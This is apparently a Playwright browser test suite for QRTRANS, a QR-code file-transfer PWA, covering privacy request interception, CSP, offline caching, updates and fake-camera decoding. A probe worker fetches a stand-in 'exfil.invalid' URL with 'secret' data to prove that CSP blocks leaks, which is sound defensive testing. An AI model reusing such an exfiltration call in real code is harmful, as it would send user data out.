import { describe, it, expect, beforeAll, afterAll, inject } from 'vitest';
import { chromium, type Browser, type BrowserContext, type BrowserContextOptions, type Page } from 'playwright';
import { createServer, type Server } from 'node:http';
import { readFile, mkdtemp, rm } from 'node:fs/promises';
import { createWriteStream, existsSync, globSync } from 'node:fs';
import { join, extname, normalize } from 'node:path';
import { tmpdir } from 'node:os';
import { once } from 'node:events';

import { packFile } from '../src/codec/pack';
import { toHex, sha256 } from '../src/codec/bytes';
import { LtEncoder } from '../src/protocol/lt-encoder';
import { decodeFrame, encodeManifestFrame } from '../src/protocol/frame';
import { FrameSchedule, cellSerial } from '../src/protocol/schedule';
import { encodeQrMatrix, PROFILES } from '../src/render/qr-encode';
import { gridSideModules, writeGridPixels } from '../src/render/qr-painter';
import { decodeImage, makeFile, randomBytes, type Rgba } from './helpers';

/**
 * 真瀏覽器測試。
 *
 * **每一個測試都攔截晒所有網絡請求**，斷言除咗自己個 origin 之外一個都冇
 * （私隱要求嘅自動化驗證）。worker 唔受頁面 CSP 管（見 workers/spawn.ts），
 * 所以呢層攔截係 worker 入面唯一嘅執行期守衛 —— 一定要每個測試都有。
 *
 * 三個部分：
 *  1. **發送端** —— app 載入、worker 起得到、QR 真係逐幀喺度變；多碼並排 +
 *     多個編碼 worker 嘅真實畫面拎嚟解碼，證明冇撞 seed、冇漏格
 *  2. **PWA** —— 離線開得到、更新要成套裝好先接手、網絡卡住都出到 app
 *  3. **假鏡頭端到端** —— 將 QR 序列打包成一條 Y4M 影片餵畀 Chromium 嘅
 *     fake camera，然後行真正嘅接收端。唯一測得到 `camera.ts`、ROI 鎖定、
 *     worker pool 同 UI 串埋一齊行唔行得通嘅方法
 */

const DIST = inject('distDir');

/** 影片解像度。QR 連靜區 105 個模組 × 4 = 420px，喺 480 度好舒服。 */
const VIDEO_SIZE = 480;
const VIDEO_FPS = 30;
/** 生成幾多幀。要夠多先收得齊（實測掉幀之下大約 1.5–2 × K）。 */
const VIDEO_FRAMES = 120;

/**
 * 搵一個行得嘅 Chromium：先睇環境有冇預先裝好嘅，冇就用 Playwright
 * 自己下載嗰個。
 */
function findChromium(): string | undefined {
  const preinstalled = globSync('/opt/pw-browsers/chromium-*/chrome-linux/chrome')[0];
  if (preinstalled) return preinstalled;
  try {
    const bundled = chromium.executablePath();
    if (bundled && existsSync(bundled)) return bundled;
  } catch {
    // Playwright 未下載過瀏覽器
  }
  return undefined;
}

// ── 靜態伺服器 ──────────────────────────────────────────

const MIME: Record<string, string> = {
  '.html': 'text/html; charset=utf-8',
  '.js': 'text/javascript',
  '.css': 'text/css',
  '.wasm': 'application/wasm',
  '.svg': 'image/svg+xml',
  '.png': 'image/png',
  '.webmanifest': 'application/manifest+json',
};

/**
 * 一個會試圖將資料送出街嘅 worker。用嚟證明 worker 真係受 CSP 管：
 * 擋得住嘅話佢會收到 securitypolicyviolation，而且請求唔會去到網絡層。
 */
const PROBE_WORKER = `
const violations = [];
self.addEventListener('securitypolicyviolation', (e) => violations.push(e.blockedURI));
let result;
try { await fetch('https://exfil.invalid/leak?d=secret'); result = 'sent'; } catch (e) { result = 'blocked'; }
await new Promise((r) => setTimeout(r, 100));
postMessage({ result, violations });
`;

/** 測試用嚟模擬網絡狀況嘅開關。 */
interface ServerControls {
  /** 收咗請求但永遠唔應（得一格訊號、唔會應嘅 Wi-Fi） */
  stall: boolean;
  /** 呢啲路徑回 503 */
  fail: RegExp | null;
  /** 改寫 sw.js 嘅內容（模擬發佈咗新版本） */
  swVersion: string | null;
}

function serveDist(): Promise<{ server: Server; base: string; controls: ServerControls }> {
  const controls: ServerControls = { stall: false, fail: null, swVersion: null };
  const server = createServer(async (req, res) => {
    if (controls.stall) return; // 故意唔應
    try {
      const url = new URL(req.url ?? '/', 'http://localhost');
      if (url.pathname === '/__probe/worker.js') {
        res.writeHead(200, { 'content-type': 'text/javascript' }).end(PROBE_WORKER);
        return;
      }
      if (controls.fail?.test(url.pathname)) {
        res.writeHead(503).end('unavailable');
        return;
      }
      let path = normalize(join(DIST, decodeURIComponent(url.pathname)));
      if (!path.startsWith(DIST)) {
        res.writeHead(403).end();
        return;
      }
      if (url.pathname === '/') path = join(DIST, 'index.html');
      let body: Buffer | string = await readFile(path);
      if (url.pathname === '/sw.js' && controls.swVersion) {
        // 新版本 = 新 cache 名 + 唔同嘅 bytes（瀏覽器靠 bytes 判斷有冇更新）
        body = body
          .toString('utf8')
          .replace(/qrtrans-[0-9a-f]{12}/, `qrtrans-${controls.swVersion}`)
          .concat(`\n// ${controls.swVersion}\n`);
      }
      res.writeHead(200, { 'content-type': MIME[extname(path)] ?? 'application/octet-stream' });
      res.end(body);
    } catch {
      res.writeHead(404).end('not found');
    }
  });
  return new Promise((resolve) => {
    server.listen(0, '127.0.0.1', () => {
      const addr = server.address();
      const port = typeof addr === 'object' && addr ? addr.port : 0;
      // 127.0.0.1 算 secure context，所以唔使 HTTPS 都用得鏡頭
      resolve({ server, base: `http://127.0.0.1:${port}`, controls });
    });
  });
}

// ── 私隱守衛 ────────────────────────────────────────────

interface Guarded {
  context: BrowserContext;
  page: Page;
  /** 企圖去其他 origin 嘅請求（全部已經被截斷） */
  external: string[];
  pageErrors: string[];
  /** 頁面層面嘅 CSP 違規（有人試過出街但俾 CSP 擋咗） */
  cspViolations(): Promise<string[]>;
}

/**
 * 開一個「所有對外請求都會被截斷並記低」嘅 context。
 * Chromium 嘅 route 連 dedicated worker 嘅請求都攔得到。
 */
async function guarded(browser: Browser, options: BrowserContextOptions = {}): Promise<Guarded> {
  const context = await browser.newContext(options);
  const external: string[] = [];
  await context.route('**/*', (route) => {
    const url = route.request().url();
    if (url.startsWith(base) || url.startsWith('blob:') || url.startsWith('data:')) return route.continue();
    external.push(url);
    return route.abort();
  });
  await context.addInitScript(() => {
    const w = window as unknown as { __cspViolations: string[] };
    w.__cspViolations = [];
    document.addEventListener('securitypolicyviolation', (e) => w.__cspViolations.push(e.blockedURI));
  });
  const page = await context.newPage();
  const pageErrors: string[] = [];
  page.on('pageerror', (e) => pageErrors.push(String(e)));
  // 第一次播放會問閃光警告（見下面專門測試）；其他測試照撳確認
  page.on('dialog', (d) => void d.accept());
  return {
    context,
    page,
    external,
    pageErrors,
    cspViolations: () =>
      page.evaluate(() => (window as unknown as { __cspViolations: string[] }).__cspViolations),
  };
}

/** 每個測試尾都要過嘅私隱檢查。 */
async function expectNothingLeft(g: Guarded): Promise<void> {
  expect(g.external, '有請求企圖去其他網域').toEqual([]);
  expect(await g.cspViolations(), '有程式碼試過出街（俾 CSP 擋咗）').toEqual([]);
  expect(g.pageErrors).toEqual([]);
}

async function waitForServiceWorker(page: Page): Promise<{ state: string; controlled: boolean }> {
  // 唔可以淨係 await `serviceWorker.ready` —— 佢喺 worker 一入 active 槽就
  // resolve，嗰陣 state 仲係 'activating'。真正要等嘅係 `controller`。
  // 用輪詢而唔係事件監聽：監聽器有 attach 時機嘅競態，一 miss 就吊死到
  // timeout，完全冇診斷資訊。輪詢超時會直接報出當時嘅真實狀態
  return page.evaluate(async () => {
    const deadline = Date.now() + 30_000;
    for (;;) {
      const reg = await navigator.serviceWorker.getRegistration();
      const state = reg?.active?.state ?? 'none';
      const controlled = !!navigator.serviceWorker.controller;
      if ((state === 'activated' && controlled) || Date.now() > deadline) return { state, controlled };
      await new Promise((r) => setTimeout(r, 100));
    }
  });
}

async function cacheInventory(page: Page): Promise<Record<string, string[]>> {
  return page.evaluate(async () => {
    const out: Record<string, string[]> = {};
    for (const name of await caches.keys()) {
      const keys = await (await caches.open(name)).keys();
      out[name] = keys.map((r) => new URL(r.url).pathname);
    }
    return out;
  });
}

async function readStats(page: Page, panel: string): Promise<Record<string, string>> {
  return page.evaluate(
    (sel) =>
      Object.fromEntries(
        [...document.querySelectorAll(`${sel} .stat`)].map((el) => [
          el.querySelector('.stat-key')!.textContent ?? '',
          el.querySelector('.stat-val')!.textContent ?? '',
        ]),
      ),
    panel,
  );
}

/** 用 DataTransfer 餵一個檔案入 file input（同用戶揀檔案一樣會觸發 change）。 */
async function chooseFile(page: Page, size: number, name: string): Promise<void> {
  await page.evaluate(
    ({ size, name }) => {
      // 用不可壓縮嘅內容：壓得細嘅話 K 會好細，manifest 插播週期跟住縮到
      // 最密（每 4–5 幀），取樣就會不斷撞到同一個 manifest 幀
      const bytes = new Uint8Array(size);
      let s = 0x12345678;
      for (let i = 0; i < bytes.length; i++) {
        s = (s + 0x9e3779b9) | 0;
        let t = s ^ (s >>> 16);
        t = Math.imul(t, 0x21f0aaad);
        t ^= t >>> 15;
        bytes[i] = t & 0xff;
      }
      const dt = new DataTransfer();
      dt.items.add(new File([bytes], name, { type: 'application/octet-stream' }));
      const input = document.querySelector<HTMLInputElement>('#file-input')!;
      input.files = dt.files;
      input.dispatchEvent(new Event('change', { bubbles: true }));
    },
    { size, name },
  );
}

// ── Y4M 影片生成 ────────────────────────────────────────

/**
 * 將一畫面（grid × grid 個 QR）畫成一幀 YUV420p（黑白，U/V 恆定 128）。
 * 排版用發送端真正嘅 `writeGridPixels`，唔係另寫一份。
 */
function gridToYuvFrame(size: number, modules: Uint8Array, grid: number, side: number): Uint8Array {
  const padded = gridSideModules(size, grid);
  const pixels = new Uint32Array(padded * padded);
  writeGridPixels(pixels, size, modules, grid);
  const rgba = new Uint8Array(pixels.buffer);

  const scale = Math.floor((side * 0.92) / padded);
  const drawn = padded * scale;
  const origin = Math.floor((side - drawn) / 2);

  const ySize = side * side;
  const cSize = (side >> 1) * (side >> 1);
  const out = new Uint8Array(ySize + cSize * 2);
  // 背景畫成中灰，模擬真實場景唔係純白 —— 順便逼二值化器做啲嘢
  out.fill(150, 0, ySize);
  out.fill(128, ySize);

  for (let my = 0; my < padded; my++) {
    for (let mx = 0; mx < padded; mx++) {
      const value = rgba[(my * padded + mx) * 4]!; // 白 255 / 黑 0
      const px0 = origin + mx * scale;
      for (let py = origin + my * scale; py < origin + (my + 1) * scale; py++) {
        out.fill(value, py * side + px0, py * side + px0 + scale);
      }
    }
  }
  return out;
}

async function buildQrVideo(
  path: string,
  payloadBytes: Uint8Array<ArrayBuffer>,
  grid = 1,
  videoSize = VIDEO_SIZE,
): Promise<{ sha256: string; fileName: string; blockCount: number }> {
  const profile = PROFILES.safe;
  const fileName = 'fake-camera.bin';
  const packed = await packFile(makeFile(fileName, payloadBytes, 'application/octet-stream'), profile.blockSize);

  // 同 encode worker 一模一樣嘅「每格播乜」
  const sessionId = 0x7f7f;
  const cells = grid * grid;
  const schedule = new FrameSchedule(
    new LtEncoder(packed.payload, packed.manifest.blockSize),
    encodeManifestFrame(sessionId, packed.manifest),
    sessionId,
    packed.manifest,
    cells,
  );

  // 逐幀寫落檔案（2×2 嘅片成百幾 MB，唔好成條砌晒先寫）
  const out = createWriteStream(path);
  const write = async (chunk: Uint8Array | string) => {
    if (!out.write(chunk)) await once(out, 'drain');
  };
  await write(`YUV4MPEG2 W${videoSize} H${videoSize} F${VIDEO_FPS}:1 Ip A1:1 C420jpeg\n`);
  const perCell = profile.size * profile.size;
  for (let frameIndex = 0; frameIndex < VIDEO_FRAMES; frameIndex++) {
    const modules = new Uint8Array(perCell * cells);
    for (let cell = 0; cell < cells; cell++) {
      const serial = cellSerial(frameIndex, cells, cell);
      modules.set(encodeQrMatrix(schedule.frameAt(serial), profile).modules, cell * perCell);
    }
    await write('FRAME\n');
    await write(gridToYuvFrame(profile.size, modules, grid, videoSize));
  }
  out.end();
  await once(out, 'finish');

  return { sha256: toHex(await sha256(payloadBytes)), fileName, blockCount: packed.manifest.blockCount };
}

function fakeCameraArgs(videoPath: string): string[] {
  return [
    '--use-fake-ui-for-media-stream',
    '--use-fake-device-for-media-stream',
    `--use-file-for-fake-video-capture=${videoPath}`,
  ];
}

/** 由 canvas 讀返每個模組嘅黑白（取模組中心嗰點），再畫成一張乾淨圖畀 zxing。 */
async function snapshotModules(page: Page, modulesPerSide: number): Promise<{ key: string; image: Rgba }> {
  const bits = await page.evaluate((n) => {
    const c = document.querySelector<HTMLCanvasElement>('#qr-canvas')!;
    const d = c.getContext('2d')!.getImageData(0, 0, c.width, c.height).data;
    const step = c.width / n;
    let s = '';
    for (let my = 0; my < n; my++) {
      const y = Math.floor((my + 0.5) * step);
      for (let mx = 0; mx < n; mx++) {
        const x = Math.floor((mx + 0.5) * step);
        s += d[(y * c.width + x) * 4]! < 128 ? '1' : '0';
      }
    }
    return s;
  }, modulesPerSide);

  const scale = 3;
  const width = modulesPerSide * scale;
  const px = new Uint32Array(width * width);
  const white = new Uint32Array(new Uint8Array([255, 255, 255, 255]).buffer)[0]!;
  const black = new Uint32Array(new Uint8Array([0, 0, 0, 255]).buffer)[0]!;
  for (let y = 0; y < width; y++) {
    for (let x = 0; x < width; x++) {
      px[y * width + x] = bits[Math.floor(y / scale) * modulesPerSide + Math.floor(x / scale)] === '1' ? black : white;
    }
  }
  return { key: bits, image: { data: new Uint8ClampedArray(px.buffer), width, height: width } };
}

// ── 測試 ────────────────────────────────────────────────

const chromiumPath = findChromium();
if (process.env.CI && !chromiumPath) {
  // CI 一定要真係行到呢啲測試 —— 佢哋係 worker 入面唯一嘅執行期私隱守衛
  throw new Error('CI 搵唔到 Chromium：唔准靜靜雞跳過真瀏覽器測試');
}

let workDir: string;
let server: Server;
let base: string;
let controls: ServerControls;

beforeAll(async () => {
  workDir = await mkdtemp(join(tmpdir(), 'qrtrans-browser-'));
  ({ server, base, controls } = await serveDist());
}, 180_000);

afterAll(async () => {
  server?.close();
  if (workDir) await rm(workDir, { recursive: true, force: true });
});

describe.skipIf(!chromiumPath)('真瀏覽器', () => {
  it('發送端：worker 起得到、QR 逐幀變、幀率達標、零外部請求', async () => {
    const browser = await chromium.launch({ executablePath: chromiumPath });
    try {
      // 封鎖 service worker = 第一次開 app 嘅情況：worker 要經 blob: 啟動器開
      const g = await guarded(browser, { serviceWorkers: 'block' });
      const consoleErrors: string[] = [];
      g.page.on('console', (m) => {
        if (m.type() === 'error') consoleErrors.push(m.text());
      });

      await g.page.goto(base, { waitUntil: 'networkidle' });
      await chooseFile(g.page, 120_000, 'browser-test.bin');
      await g.page.selectOption('#profile-select', 'balanced');
      await g.page.selectOption('#grid-select', '1');
      await g.page.selectOption('#fps-select', '30');
      await g.page.click('#send-start');
      await g.page.waitForSelector('#send-playing:not([hidden])', { timeout: 15_000 });
      // 等到 canvas 量好尺寸（唔再係 300px 預設值）
      await g.page.waitForFunction(
        () => (document.querySelector('#qr-canvas') as HTMLCanvasElement).width !== 300,
        { timeout: 15_000 },
      );

      const hashes: number[] = [];
      let canvasWidth = 0;
      for (let i = 0; i < 12; i++) {
        const snap = await g.page.evaluate(() => {
          const c = document.querySelector<HTMLCanvasElement>('#qr-canvas')!;
          const d = c.getContext('2d')!.getImageData(0, 0, c.width, c.height).data;
          let h = 2166136261;
          for (let j = 0; j < d.length; j += 97) {
            h ^= d[j]!;
            h = Math.imul(h, 16777619);
          }
          return { hash: h >>> 0, width: c.width };
        });
        hashes.push(snap.hash);
        canvasWidth = snap.width;
        await g.page.waitForTimeout(60);
      }

      await g.page.waitForTimeout(1200);
      const stats = await readStats(g.page, '#send-stats');

      // 畫面真係喺度閃：12 個取樣至少要有 8 個唔同嘅幀
      expect(new Set(hashes).size).toBeGreaterThanOrEqual(8);
      // canvas 要真係量過尺寸，而且要盡量填滿可用空間。單碼 v27 = 133 個
      // 模組，整數倍損失細，所以應該係 133 嘅倍數
      expect(canvasWidth).toBeGreaterThan(300);
      expect(canvasWidth % 133).toBe(0);
      // 門檻定得鬆過目標（30fps）：CI runner 冇 GPU 又要同其他 job 爭 CPU。
      // 呢度想捉嘅係「管線塞死咗」，唔係量度真實效能
      expect(Number(stats['實際 FPS'])).toBeGreaterThan(15);
      expect(Number(stats['已播幀數'])).toBeGreaterThan(20);
      expect(consoleErrors).toEqual([]);
      await expectNothingLeft(g);
    } finally {
      await browser.close();
    }
  }, 180_000);

  it('UI 細節：收埋嘅嘢真係收埋、拖放區撳一下彈一次、方向鍵轉 tab、閃光警告問一次', async () => {
    const browser = await chromium.launch({ executablePath: chromiumPath });
    try {
      const g = await guarded(browser, { serviceWorkers: 'block' });
      const dialogs: string[] = [];
      g.page.on('dialog', (d) => dialogs.push(d.message()));
      await g.page.goto(base, { waitUntil: 'networkidle' });

      // `.install-bar { display:flex }` 會蓋過瀏覽器預設嘅 [hidden] —— 以前個
      // 安裝提示收唔埋、撳 ✕ 都冇反應
      const display = (sel: string) => g.page.evaluate((s) => getComputedStyle(document.querySelector(s)!).display, sel);
      expect(await g.page.getAttribute('#install-bar', 'hidden')).not.toBeNull();
      expect(await display('#install-bar')).toBe('none');
      expect(await display('#update-bar')).toBe('none');
      expect(await display('#camera-picker')).toBe('none');

      // 拖放區以前係 <label> 包住 input，再加埋 click() —— 撳一下彈兩次揀檔案
      let choosers = 0;
      g.page.on('filechooser', () => choosers++);
      await g.page.click('#drop-zone');
      await g.page.waitForTimeout(300);
      expect(choosers).toBe(1);
      await g.page.focus('#drop-zone');
      await g.page.keyboard.press('Enter');
      await g.page.waitForTimeout(300);
      expect(choosers).toBe(2);

      // 方向鍵轉 tab，焦點跟住去
      await g.page.focus('#tab-send');
      await g.page.keyboard.press('ArrowRight');
      expect(await g.page.isVisible('#view-receive')).toBe(true);
      expect(await g.page.evaluate(() => document.activeElement?.id)).toBe('tab-receive');
      expect(await g.page.getAttribute('#tab-receive', 'tabindex')).toBe('0');
      expect(await g.page.getAttribute('#tab-send', 'tabindex')).toBe('-1');
      await g.page.keyboard.press('ArrowLeft');
      expect(await g.page.isVisible('#view-send')).toBe(true);

      // 閃光警告：第一次播之前問，確認咗之後唔再問
      await chooseFile(g.page, 5_000, 'a.bin');
      await g.page.click('#send-start');
      await g.page.waitForSelector('#send-playing:not([hidden])', { timeout: 15_000 });
      expect(dialogs).toHaveLength(1);
      expect(dialogs[0]).toContain('癲癇');
      await g.page.click('#send-stop');
      await g.page.click('#send-start');
      await g.page.waitForSelector('#send-playing:not([hidden])', { timeout: 15_000 });
      expect(dialogs).toHaveLength(1);

      // 播緊嘢嗰陣轉 tab 要問，唔好一撳就斷咗（呢度撳咗確定，所以會轉過去）
      await g.page.click('#tab-receive');
      expect(dialogs).toHaveLength(2);
      expect(dialogs[1]).toContain('播緊檔案');
      expect(await g.page.isVisible('#view-receive')).toBe(true);
      expect(await g.page.isHidden('#send-playing')).toBe(true);
      // 冇嘢傳緊就唔使問
      await g.page.click('#tab-send');
      expect(dialogs).toHaveLength(2);
      await expectNothingLeft(g);
    } finally {
      await browser.close();
    }
  }, 120_000);

  it('發送端：預設 2×2 + 60fps（兩個編碼 worker）嘅真實畫面，每格都解得到、seed 冇撞', async () => {
    // 60fps × 4 格 = 每秒 240 個碼 → 開兩個 worker，各自負責一半畫面。
    // 分工本身（ScreenCursor）喺 schedule.test.ts 有單元測試；呢度係成條
    // 真管線嘅整合測試：真 worker、真 painter 排版、真 canvas
    const browser = await chromium.launch({ executablePath: chromiumPath });
    try {
      const g = await guarded(browser, { viewport: { width: 1400, height: 1500 } });
      await g.page.goto(base, { waitUntil: 'networkidle' });
      // 等 SW 接管：呢個測試順便覆蓋「經 SW 加 CSP header」嗰條開 worker 嘅路
      expect(await waitForServiceWorker(g.page)).toEqual({ state: 'activated', controlled: true });

      await chooseFile(g.page, 400_000, 'grid-test.bin');
      await g.page.selectOption('#profile-select', 'balanced');
      await g.page.selectOption('#grid-select', '2');
      await g.page.selectOption('#fps-select', '60');
      await g.page.click('#send-start');
      await g.page.waitForSelector('#send-playing:not([hidden])', { timeout: 15_000 });
      await g.page.waitForFunction(
        () => (document.querySelector('#qr-canvas') as HTMLCanvasElement).width !== 300,
        { timeout: 15_000 },
      );
      await g.page.waitForTimeout(300);

      const modulesPerSide = gridSideModules(PROFILES.balanced.size, 2);
      const snapshots = new Map<string, Rgba>();
      for (let i = 0; i < 16 && snapshots.size < 10; i++) {
        const snap = await snapshotModules(g.page, modulesPerSide);
        snapshots.set(snap.key, snap.image); // 同一幀影到兩次就當一次
        await g.page.waitForTimeout(40);
      }
      expect(snapshots.size).toBeGreaterThanOrEqual(6);

      const seeds: number[] = [];
      const frameIndices = new Set<number>();
      for (const image of snapshots.values()) {
        const frames = (await decodeImage(image)).map((b) => decodeFrame(b));
        expect(frames.filter(Boolean), '一個畫面應該解到 4 個碼').toHaveLength(4);
        const data = frames.filter((f) => f?.kind === 'data').map((f) => (f?.kind === 'data' ? f.seed : -1));
        // 同一個畫面嘅 4 格係連續 4 個 serial（manifest 佔咗嘅格除外）
        const first = Math.floor(data[0]! / 4);
        for (const seed of data) expect(Math.floor(seed / 4), `seeds ${data}`).toBe(first);
        frameIndices.add(first);
        seeds.push(...data);
      }
      expect(new Set(seeds).size, `撞 seed：${seeds.join(',')}`).toBe(seeds.length);
      // 兩個 worker 都真係有份：單數同雙數嘅畫面編號都要見到
      expect([...frameIndices].some((f) => f % 2 === 0)).toBe(true);
      expect([...frameIndices].some((f) => f % 2 === 1)).toBe(true);

      const stats = await readStats(g.page, '#send-stats');
      expect(stats['緩衝']).toContain('2w');
      await expectNothingLeft(g);
    } finally {
      await browser.close();
    }
  }, 180_000);

  it('worker 真係受 CSP 管：兩條開 worker 嘅路，外送請求都俾瀏覽器擋咗', async () => {
    // 同源 URL 開嘅 worker 唔受頁面 <meta> CSP 管 —— 呢個測試證明 app 嘅
    // 兩條路（見 workers/spawn.ts）都補返咗
    const browser = await chromium.launch({ executablePath: chromiumPath });
    try {
      type ProbeResult = { result: string; violations: string[] };
      const runProbe = (page: Page, viaBlob: boolean) =>
        page.evaluate(async (blob) => {
          const url = new URL('./__probe/worker.js', document.baseURI).href;
          const worker = blob
            ? new Worker(
                URL.createObjectURL(new Blob([`import ${JSON.stringify(url)};`], { type: 'text/javascript' })),
                { type: 'module' },
              )
            : new Worker(url, { type: 'module' });
          return new Promise<ProbeResult>((resolve) => {
            worker.onmessage = (e) => resolve(e.data as ProbeResult);
            worker.onerror = (e) => resolve({ result: `error: ${e.message}`, violations: [] });
          });
        }, viaBlob);

      // 路一：頁面俾 SW 接管 → 直接用 URL 開，靠 SW 加嘅 CSP header
      const withSw = await guarded(browser);
      await withSw.page.goto(base, { waitUntil: 'networkidle' });
      expect(await waitForServiceWorker(withSw.page)).toEqual({ state: 'activated', controlled: true });
      const viaSw = await runProbe(withSw.page, false);
      expect(viaSw.result).toBe('blocked');
      expect(viaSw.violations.join()).toContain('exfil.invalid');
      expect(withSw.external, '請求去到咗網絡層 —— worker 冇 CSP').toEqual([]);

      // 路二：未有 SW → blob: 啟動器，繼承頁面嘅 CSP
      const noSw = await guarded(browser, { serviceWorkers: 'block' });
      await noSw.page.goto(base, { waitUntil: 'networkidle' });
      const viaBlob = await runProbe(noSw.page, true);
      expect(viaBlob.result).toBe('blocked');
      expect(viaBlob.violations.join()).toContain('exfil.invalid');
      expect(noSw.external, '請求去到咗網絡層 —— worker 冇 CSP').toEqual([]);
    } finally {
      await browser.close();
    }
  }, 120_000);

  it('PWA：service worker 裝到，之後完全離線都開得到 app', async () => {
    const browser = await chromium.launch({ executablePath: chromiumPath });
    try {
      const g = await guarded(browser);
      await g.page.goto(base, { waitUntil: 'networkidle' });
      expect(await waitForServiceWorker(g.page)).toEqual({ state: 'activated', controlled: true });

      // 確認 precache 真係入咗 cache，唔係得個殼
      const inventory = await cacheInventory(g.page);
      const names = Object.keys(inventory).filter((n) => n.startsWith('qrtrans-'));
      expect(names).toHaveLength(1);
      const urls = inventory[names[0]!]!;
      // 核心功能所需嘅嘢一個都唔可以少
      expect(urls.some((u) => u.endsWith('.wasm')), '冇快取 wasm').toBe(true);
      expect(urls.some((u) => /encode\.worker/.test(u)), '冇快取 encode worker').toBe(true);
      expect(urls.some((u) => /decode\.worker/.test(u)), '冇快取 decode worker').toBe(true);

      // ── 拔網線 ──
      await g.context.setOffline(true);
      await g.page.goto(base, { waitUntil: 'domcontentloaded', timeout: 20_000 });
      await g.page.waitForSelector('#view-send:not([hidden])', { timeout: 15_000 });
      expect(await g.page.textContent('.brand-mark')).toContain('QRTRANS');

      // 更緊要嘅係：離線之下核心功能仲要行得。揀個檔案、開始播 —— 呢一步
      // 會 load encode worker（lazy 嘅），冇快取到就會喺度死
      await chooseFile(g.page, 5_000, 'offline.bin');
      await g.page.click('#send-start');
      await g.page.waitForSelector('#send-playing:not([hidden])', { timeout: 15_000 });
      await g.page.waitForFunction(
        () => (document.querySelector('#qr-canvas') as HTMLCanvasElement).width !== 300,
        { timeout: 15_000 },
      );
      await g.page.waitForTimeout(800);
      const stats = await readStats(g.page, '#send-stats');
      expect(Number(stats['已播幀數']), '離線之下 QR 播唔郁 —— worker 或者 wasm 冇快取到').toBeGreaterThan(5);
      await expectNothingLeft(g);
    } finally {
      await browser.close();
    }
  }, 180_000);

  it('PWA 更新：要成套裝好先接手；裝好之後出提示，用戶撳咗先切換', async () => {
    const browser = await chromium.launch({ executablePath: chromiumPath });
    try {
      const g = await guarded(browser);
      await g.page.goto(base, { waitUntil: 'networkidle' });
      expect(await waitForServiceWorker(g.page)).toEqual({ state: 'activated', controlled: true });
      const [oldCache] = Object.keys(await cacheInventory(g.page));
      expect(oldCache).toMatch(/^qrtrans-/);

      const update = () =>
        g.page.evaluate(async () => {
          const reg = (await navigator.serviceWorker.getRegistration())!;
          await reg.update().catch(() => undefined);
          const deadline = Date.now() + 20_000;
          while (reg.installing && Date.now() < deadline) await new Promise((r) => setTimeout(r, 100));
          return { waiting: !!reg.waiting };
        });

      // ── 發佈新版本，但 1MB 嘅 wasm 喺下載途中失敗（差訊號好常見）──
      controls.swVersion = 'updatev2abcd';
      controls.fail = /\.wasm$/;
      expect(await update(), '唔完整嘅新版本唔准接手').toEqual({ waiting: false });
      const afterFailure = await cacheInventory(g.page);
      expect(Object.keys(afterFailure), '唔完整嘅 cache 要清走、舊嘅要留住').toEqual([oldCache]);
      expect(afterFailure[oldCache!]!.some((u) => u.endsWith('.wasm')), '舊 cache 嘅 wasm 冇咗').toBe(true);
      expect(await g.page.isHidden('#update-bar')).toBe(true);

      // ── 網絡好返，新版本成套裝好 ──
      controls.fail = null;
      expect(await update()).toEqual({ waiting: true });
      await g.page.waitForSelector('#update-bar:not([hidden])', { timeout: 10_000 });
      // 用戶未撳之前，舊版照用
      expect(Object.keys(await cacheInventory(g.page)).sort()).toEqual([oldCache, 'qrtrans-updatev2abcd'].sort());

      // ── 用戶撳更新：新版接手、頁面重新載入、舊 cache 清走 ──
      await Promise.all([g.page.waitForEvent('load', { timeout: 20_000 }), g.page.click('#update-btn')]);
      await expect
        .poll(async () => Object.keys(await cacheInventory(g.page)), { timeout: 10_000 })
        .toEqual(['qrtrans-updatev2abcd']);
      await expectNothingLeft(g);
    } finally {
      controls.swVersion = null;
      controls.fail = null;
      await browser.close();
    }
  }, 180_000);

  it('PWA：網絡卡住（有連線但冇回應）都唔會白畫面，幾秒內出 cache 嘅 app', async () => {
    const browser = await chromium.launch({ executablePath: chromiumPath });
    try {
      const g = await guarded(browser);
      await g.page.goto(base, { waitUntil: 'networkidle' });
      expect(await waitForServiceWorker(g.page)).toEqual({ state: 'activated', controlled: true });

      controls.stall = true;
      const t0 = Date.now();
      await g.page.goto(base, { waitUntil: 'domcontentloaded', timeout: 20_000 });
      await g.page.waitForSelector('#view-send:not([hidden])', { timeout: 15_000 });
      const elapsed = Date.now() - t0;
      expect(await g.page.textContent('.brand-mark')).toContain('QRTRANS');
      expect(elapsed, `用咗 ${elapsed} ms 先出畫面`).toBeLessThan(10_000);
      await expectNothingLeft(g);
    } finally {
      controls.stall = false;
      await browser.close();
    }
  }, 120_000);

  it('接收端：2×2 多碼並排 —— 一個相機幀一次收 4 個獨立 fountain 包', async () => {
    // 多碼並排嘅整個賣點：實測多符號解碼幾乎唔使額外時間（2×2 同 1×1
    // 一樣快），所以四個碼一個價。呢個測試證明成條路真係通 ——
    // 發送端排格、接收端一次解晒、ROI 框住成個 grid 而唔係其中一格。
    const videoPath = join(workDir, 'grid.y4m');
    // 影片要夠大先夠 4 格各自有 3px/module（v20 = 105 模組 × 2 = 210）
    const { sha256: hash, fileName } = await buildQrVideo(videoPath, randomBytes(14_000, 0x9001), 2, 960);

    const browser = await chromium.launch({ executablePath: chromiumPath, args: fakeCameraArgs(videoPath) });
    try {
      const g = await guarded(browser, { permissions: ['camera'] });
      await g.page.goto(`${base}#receive`, { waitUntil: 'networkidle' });
      // 等 SW 接管：解碼 worker 行「SW 加 CSP header」嗰條路
      expect(await waitForServiceWorker(g.page)).toEqual({ state: 'activated', controlled: true });
      await g.page.click('#recv-start');
      await g.page.waitForSelector('#recv-scanning:not([hidden])', { timeout: 20_000 });
      await g.page.waitForSelector('#recv-done:not([hidden])', { timeout: 120_000 });

      const banner = (await g.page.textContent('#recv-banner'))!;
      const meta = (await g.page.textContent('#recv-meta'))!;
      const stats = await readStats(g.page, '#recv-stats');

      expect(banner).toContain('傳輸完成');
      expect(banner).not.toContain('對唔上');
      expect(meta).toContain(hash);
      expect(meta).toContain(fileName);
      // 關鍵斷言：DECODE FPS 顯示「× N 格」，即係真係一幀解到多過一個符號
      expect(stats['DECODE FPS'], `冇一次過解到多格：${stats['DECODE FPS']}`).toContain('格');
      // 解到嘅符號總數要遠多過相機幀數
      expect(Number(stats['已解符號'])).toBeGreaterThan(20);
      await expectNothingLeft(g);
    } finally {
      await browser.close();
    }
  }, 240_000);

  describe('收到一半', () => {
    // 60 KB / 644 B ≈ 94 個 block，片入面得 112 個唔同嘅包 —— 測試期間收唔完，
    // 但仲有新包可以收，所以睇得出「之後仲有冇進度」
    let videoPath: string;
    beforeAll(async () => {
